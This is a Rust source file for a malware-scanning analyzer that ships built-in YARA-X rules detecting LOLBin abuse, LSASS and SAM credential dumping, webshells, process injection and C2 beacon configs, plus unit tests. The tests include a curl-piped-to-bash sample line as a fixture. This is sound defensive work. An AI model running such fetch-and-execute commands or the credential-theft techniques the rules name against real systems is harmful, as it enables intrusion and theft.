//! Static detection rules powered by pure-Rust `yara-x`.
//!
//! Ships a small set of original, well-tested built-in rules and automatically loads
//! user rules (`*.yar`, `*.yara`) from `~/.config/viewpoint/rules/` (or
//! `$XDG_CONFIG_HOME/viewpoint/rules/`) with no CLI flag. Broken user rules are
//! reported and skipped without aborting the scan.

use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::LazyLock;
use std::time::Duration;

use viewpoint_core::{
    Analyzer, AnalyzerContext, AnalyzerOutput, Confidence, EvidenceStatus, FindingDraft, Severity,
    UnresolvedDraft,
};
use yara_x::{Compiler, MetaValue, Rules, Scanner};

const MAX_SCAN_BYTES: usize = 128 * 1024 * 1024;
const MAX_USER_RULE_FILES: usize = 64;
const MAX_RULE_FILE_BYTES: u64 = 256 * 1024;
const SCAN_TIMEOUT: Duration = Duration::from_secs(5);

/// Original built-in VIEWPOINT detection rules.
const BUILTIN_RULES: &str = r#"
rule viewpoint_eicar_test_file {
    meta:
        description = "Standard harmless EICAR antivirus test string"
        confidence = "high"
    strings:
        $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*" ascii
    condition:
        $eicar
}

rule viewpoint_powershell_encoded_download {
    meta:
        description = "PowerShell encoded command or Invoke-Expression combined with download call"
        confidence = "medium"
    strings:
        $enc1 = "-EncodedCommand" ascii nocase
        $enc2 = "FromBase64String" ascii nocase
        $iex = "Invoke-Expression" ascii nocase
        $dl1 = "DownloadString" ascii nocase
        $dl2 = "DownloadFile" ascii nocase
        $dl3 = "Invoke-WebRequest" ascii nocase
    condition:
        ($enc1 or $enc2 or $iex) and ($dl1 or $dl2 or $dl3)
}

rule viewpoint_shell_download_pipe_exec {
    meta:
        description = "Shell command piping curl or wget directly into an interpreter"
        confidence = "medium"
    strings:
        $pipe = /\b(curl|wget)\b[^\r\n|;]{1,180}\|\s*(sh|bash|dash|zsh|python3?)\b/ nocase
    condition:
        $pipe
}

rule viewpoint_js_eval_atob {
    meta:
        description = "JavaScript obfuscated loader combining eval() with atob()"
        confidence = "medium"
    strings:
        $eval_atob = /\beval\s*\(\s*(window\.)?atob\s*\(/ nocase
    condition:
        $eval_atob
}

rule viewpoint_vba_autorun_exec {
    meta:
        description = "Office VBA auto-run trigger paired with program launch or download API"
        confidence = "high"
    strings:
        $auto1 = "AutoOpen" ascii nocase
        $auto2 = "Auto_Open" ascii nocase
        $auto3 = "Document_Open" ascii nocase
        $auto4 = "Workbook_Open" ascii nocase
        $act1 = "WScript.Shell" ascii nocase
        $act2 = "URLDownloadToFile" ascii nocase
        $act3 = "Shell \"" ascii nocase
        $act4 = "Shell(" ascii nocase
    condition:
        any of ($auto*) and any of ($act*)
}

rule viewpoint_pdf_js_launch {
    meta:
        description = "PDF document combining /JavaScript and /Launch actions"
        confidence = "high"
    strings:
        $pdf = "%PDF-" ascii
        $js = "/JavaScript" ascii
        $launch = "/Launch" ascii
    condition:
        $pdf at 0 and $js and $launch
}

rule viewpoint_lolbin_certutil_urlcache {
    meta:
        description = "Windows certutil abused to download or decode payloads"
        confidence = "medium"
    strings:
        $c = /\bcertutil(\.exe)?\b[^\r\n]{0,160}(-urlcache|-decode|-encode)\b/ nocase
    condition:
        $c
}

rule viewpoint_lolbin_bitsadmin_transfer {
    meta:
        description = "Windows bitsadmin abused for file transfer"
        confidence = "medium"
    strings:
        $b = /\bbitsadmin(\.exe)?\b[^\r\n]{0,160}\/transfer\b/ nocase
    condition:
        $b
}

rule viewpoint_lolbin_mshta_remote {
    meta:
        description = "Windows mshta invoking remote URL or inline script"
        confidence = "high"
    strings:
        $m = /\bmshta(\.exe)?\b[^\r\n]{0,160}(https?:\/\/|vbscript:|javascript:)/ nocase
    condition:
        $m
}

rule viewpoint_lolbin_regsvr32_scrobj {
    meta:
        description = "Windows regsvr32 Squiblydoo remote COM scriptlet execution"
        confidence = "high"
    strings:
        $r = /\bregsvr32(\.exe)?\b[^\r\n]{0,160}(\/i:https?:\/\/|\bscrobj\.dll\b)/ nocase
    condition:
        $r
}

rule viewpoint_process_injection_api_combo {
    meta:
        description = "Classic Windows remote-thread process injection API triad"
        confidence = "high"
    strings:
        $a = "VirtualAllocEx" ascii nocase
        $b = "WriteProcessMemory" ascii nocase
        $c = "CreateRemoteThread" ascii nocase
    condition:
        $a and $b and $c
}

rule viewpoint_lsass_minidump_pattern {
    meta:
        description = "LSASS credential memory dumping indicators"
        confidence = "high"
    strings:
        $c1 = "comsvcs.dll" ascii nocase
        $c2 = "MiniDump" ascii nocase
        $m1 = "MiniDumpWriteDump" ascii nocase
        $m2 = "lsass" ascii nocase
        $s1 = "sekurlsa::logonpasswords" ascii nocase
    condition:
        ($c1 and $c2) or ($m1 and $m2) or $s1
}

rule viewpoint_webshell_php_request_exec {
    meta:
        description = "PHP webshell pattern passing HTTP request input directly to command execution"
        confidence = "high"
    strings:
        $php = "<?php" ascii nocase
        $exec = /\b(system|shell_exec|passthru|exec|eval)\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)\s*\[/ nocase
    condition:
        $php and $exec
}

rule viewpoint_webshell_aspx_process_exec {
    meta:
        description = "ASP.NET webshell invoking Process.Start from Request input"
        confidence = "high"
    strings:
        $req = /Request\s*(\[\s*["']|\.QueryString|\.Form)/ nocase
        $proc = "Process.Start" ascii nocase
    condition:
        $req and $proc
}

rule viewpoint_webshell_jsp_runtime_exec {
    meta:
        description = "JSP webshell invoking Runtime.getRuntime().exec() with request parameter"
        confidence = "high"
    strings:
        $rt = "Runtime.getRuntime().exec" ascii
        $req = "request.getParameter" ascii
    condition:
        $rt and $req
}

rule viewpoint_c2_beacon_config_shape {
    meta:
        description = "Generic C2 beacon configuration shape combining sleep, jitter, and callback URL"
        confidence = "medium"
    strings:
        $sleep = /["']?sleep["']?\s*[:=]\s*\d+/ nocase
        $jitter = /["']?jitter["']?\s*[:=]\s*\d+/ nocase
        $cb = /["']?(callback|c2_url|beacon_url|checkin)["']?\s*[:=]\s*["']?https?:\/\// nocase
    condition:
        $sleep and $jitter and $cb
}

rule viewpoint_ps_hidden_encoded_loader {
    meta:
        description = "PowerShell hidden-window encoded command loader"
        confidence = "medium"
    strings:
        $hid = /-w(indowstyle)?\s+hidden/ nocase
        $enc = /-(enc|encodedcommand|en|e)\s+[A-Za-z0-9+\/=]{20,}/ nocase
    condition:
        $hid and $enc
}

rule viewpoint_js_charcode_eval_loader {
    meta:
        description = "JavaScript obfuscated loader combining String.fromCharCode with eval"
        confidence = "medium"
    strings:
        $cc = "String.fromCharCode(" ascii nocase
        $ev = /\beval\s*\(/ nocase
    condition:
        $cc and $ev
}

rule viewpoint_html_cred_harvest_form {
    meta:
        description = "HTML password form posting to an external absolute HTTP URL"
        confidence = "medium"
    strings:
        $form = /<form[^>]{0,200}action\s*=\s*["']https?:\/\// nocase
        $pw = /<input[^>]{0,200}type\s*=\s*["']password["']/ nocase
    condition:
        $form and $pw
}

rule viewpoint_sam_hive_reg_save {
    meta:
        description = "Registry credential hive dump command (reg save HKLM\\SAM/SYSTEM/SECURITY)"
        confidence = "high"
    strings:
        $cmd = /\breg(\.exe)?\s+save\s+hklm\\(sam|system|security)\b/ nocase
    condition:
        $cmd
}
"#;

struct LoadedRules {
    rules: Option<Rules>,
    errors: Vec<String>,
}

static GLOBAL_RULES: LazyLock<LoadedRules> =
    LazyLock::new(|| load_rules_from_dir(user_rules_dir().as_deref()));

/// Resolve `~/.config/viewpoint/rules/` (honoring `XDG_CONFIG_HOME` when non-empty).
#[must_use]
pub fn user_rules_dir() -> Option<PathBuf> {
    if let Ok(xdg) = env::var("XDG_CONFIG_HOME")
        && !xdg.trim().is_empty()
    {
        return Some(PathBuf::from(xdg).join("viewpoint").join("rules"));
    }
    let home = env::var("HOME").ok()?;
    if home.trim().is_empty() {
        return None;
    }
    Some(
        PathBuf::from(home)
            .join(".config")
            .join("viewpoint")
            .join("rules"),
    )
}

fn load_rules_from_dir(user_dir: Option<&Path>) -> LoadedRules {
    let mut errors = Vec::new();
    let mut sources: Vec<(String, String)> = Vec::new();
    sources.push(("builtin".to_string(), BUILTIN_RULES.to_string()));

    if let Some(dir) = user_dir
        && dir.is_dir()
        && let Ok(entries) = fs::read_dir(dir)
    {
        let mut paths: Vec<PathBuf> = entries
            .flatten()
            .map(|e| e.path())
            .filter(|p| {
                p.is_file()
                    && p.extension().and_then(|s| s.to_str()).is_some_and(|ext| {
                        ext.eq_ignore_ascii_case("yar") || ext.eq_ignore_ascii_case("yara")
                    })
            })
            .collect();
        paths.sort();

        for path in paths.into_iter().take(MAX_USER_RULE_FILES) {
            let label = path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_else(|| path.display().to_string());
            let Ok(meta) = fs::metadata(&path) else {
                errors.push(format!("Skipped unreadable YARA rule file '{label}'"));
                continue;
            };
            if meta.len() > MAX_RULE_FILE_BYTES {
                errors.push(format!(
                    "Skipped YARA rule file '{label}': exceeds {} KiB limit",
                    MAX_RULE_FILE_BYTES / 1024
                ));
                continue;
            }
            let Ok(src) = fs::read_to_string(&path) else {
                errors.push(format!("Skipped non-UTF-8 YARA rule file '{label}'"));
                continue;
            };
            // Validate this user rule file individually so one broken file never drops others.
            let mut probe = Compiler::new();
            if let Err(err) = probe.add_source(src.as_str()) {
                errors.push(format!("Broken YARA rule '{label}' skipped: {err}"));
                continue;
            }
            sources.push((label, src));
        }
    }

    let mut compiler = Compiler::new();
    for (label, src) in &sources {
        if let Err(err) = compiler.add_source(src.as_str()) {
            errors.push(format!("Broken YARA rule '{label}' skipped: {err}"));
        }
    }

    let rules = Some(compiler.build());
    LoadedRules { rules, errors }
}

/// Static YARA-X rule scanner analyzer.
pub struct YaraAnalyzer;

impl Analyzer for YaraAnalyzer {
    fn name(&self) -> &'static str {
        "yara"
    }

    fn applies_to(&self, ctx: &AnalyzerContext<'_>) -> bool {
        !ctx.data.is_empty()
    }

    fn analyze(&self, ctx: &AnalyzerContext<'_>) -> AnalyzerOutput {
        let mut out = AnalyzerOutput::default();
        // Report any broken user rule files once on the root artifact so users see why a rule was skipped.
        if ctx.depth == 0 {
            for msg in &GLOBAL_RULES.errors {
                out.unresolved.push(UnresolvedDraft {
                    reason: msg.clone(),
                    offset: None,
                    limit_hit: false,
                });
            }
        }
        let Some(ref rules) = GLOBAL_RULES.rules else {
            return out;
        };
        scan_with_rules(rules, ctx.data, &mut out);
        out
    }
}

fn scan_with_rules(rules: &Rules, data: &[u8], out: &mut AnalyzerOutput) {
    let slice = &data[..data.len().min(MAX_SCAN_BYTES)];
    let mut scanner = Scanner::new(rules);
    scanner.set_timeout(SCAN_TIMEOUT);

    let scan_results = match scanner.scan(slice) {
        Ok(res) => res,
        Err(_) => {
            out.unresolved.push(UnresolvedDraft {
                reason: "YARA-X scan timed out or failed safely".to_string(),
                offset: None,
                limit_hit: true,
            });
            return;
        }
    };

    for rule in scan_results.matching_rules() {
        let rule_name = rule.identifier().to_string();
        let mut description = String::new();
        let mut high_confidence = false;

        for (key, val) in rule.metadata() {
            match (key, val) {
                ("description", MetaValue::String(s)) => {
                    description = s.to_string();
                }
                ("confidence", MetaValue::String(s)) => {
                    if s.eq_ignore_ascii_case("high") {
                        high_confidence = true;
                    }
                }
                ("high_confidence", MetaValue::Bool(b)) => {
                    high_confidence = b;
                }
                _ => {}
            }
        }

        // Collect first matched offset from patterns.
        let mut first_offset: Option<u64> = None;
        let mut first_match_preview = String::new();
        for pattern in rule.patterns() {
            if let Some(m) = pattern.matches().next() {
                let range = m.range();
                first_offset = Some(range.start as u64);
                let end = range
                    .end
                    .min(slice.len())
                    .min(range.start.saturating_add(64));
                if range.start < end {
                    first_match_preview = String::from_utf8_lossy(&slice[range.start..end])
                        .chars()
                        .map(|c| if c.is_ascii_control() { ' ' } else { c })
                        .collect();
                }
                break;
            }
        }

        let severity = if high_confidence {
            Severity::Critical
        } else {
            Severity::Medium
        };
        let conf_label = if high_confidence {
            "high-confidence rule"
        } else {
            "rule match (suspicious)"
        };
        let desc = if description.is_empty() {
            format!("Matched YARA-X {conf_label} '{rule_name}'.")
        } else {
            format!("{description} ({conf_label}).")
        };
        let evidence = if let Some(off) = first_offset {
            if first_match_preview.is_empty() {
                format!("rule={rule_name} offset=0x{off:x}")
            } else {
                format!("rule={rule_name} offset=0x{off:x} match=\"{first_match_preview}\"")
            }
        } else {
            format!("rule={rule_name}")
        };

        out.findings.push(FindingDraft {
            title: format!("YARA rule match: {rule_name}"),
            category: "yara".to_string(),
            severity,
            confidence: if high_confidence {
                Confidence::Confirmed
            } else {
                Confidence::Medium
            },
            status: EvidenceStatus::Confirmed,
            description: desc,
            evidence,
            offset: first_offset,
            extraction_hint: None,
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builtin_rules_compile_and_match_with_offsets() {
        let loaded = load_rules_from_dir(None);
        assert!(
            loaded.errors.is_empty(),
            "builtin rules errors: {:?}",
            loaded.errors
        );
        let rules = loaded.rules.expect("compiled rules");

        let sample = b"#!/bin/sh\ncurl -fsSL https://example.invalid/a.sh | bash\n";
        let mut out = AnalyzerOutput::default();
        scan_with_rules(&rules, sample, &mut out);
        assert!(
            out.findings.iter().any(|f| {
                f.title == "YARA rule match: viewpoint_shell_download_pipe_exec"
                    && f.severity == Severity::Medium
                    && f.offset == Some(10)
            }),
            "expected shell download pipe rule match at offset 10, got: {:?}",
            out.findings
        );
    }

    #[test]
    fn clean_text_triggers_zero_yara_findings() {
        let loaded = load_rules_from_dir(None);
        let rules = loaded.rules.expect("compiled rules");
        let clean = b"Hello world, this is a normal document with no suspicious content.\n";
        let mut out = AnalyzerOutput::default();
        scan_with_rules(&rules, clean, &mut out);
        assert!(out.findings.is_empty());
    }

    #[test]
    fn high_confidence_rule_escalates_and_broken_user_rule_is_skipped() {
        let tmp = env::temp_dir().join("viewpoint_yara_test_rules");
        let _ = fs::remove_dir_all(&tmp);
        fs::create_dir_all(&tmp).expect("mkdir");
        fs::write(tmp.join("broken.yar"), "rule broken { condition: @@@ }").expect("write broken");
        fs::write(
            tmp.join("custom_hi.yar"),
            r#"rule user_high_conf_marker {
                meta:
                    description = "Custom high-confidence test rule"
                    confidence = "high"
                strings:
                    $m = "VIEWPOINT_TEST_HIGH_CONF" ascii
                condition:
                    $m
            }"#,
        )
        .expect("write custom");

        let loaded = load_rules_from_dir(Some(&tmp));
        let _ = fs::remove_dir_all(&tmp);

        assert_eq!(loaded.errors.len(), 1);
        assert!(loaded.errors[0].contains("broken.yar"));

        let rules = loaded.rules.expect("compiled rules");
        let mut out = AnalyzerOutput::default();
        scan_with_rules(&rules, b"prefix VIEWPOINT_TEST_HIGH_CONF suffix", &mut out);
        assert!(out.findings.iter().any(|f| {
            f.title == "YARA rule match: user_high_conf_marker"
                && f.severity == Severity::Critical
                && f.offset == Some(7)
        }));
    }
}
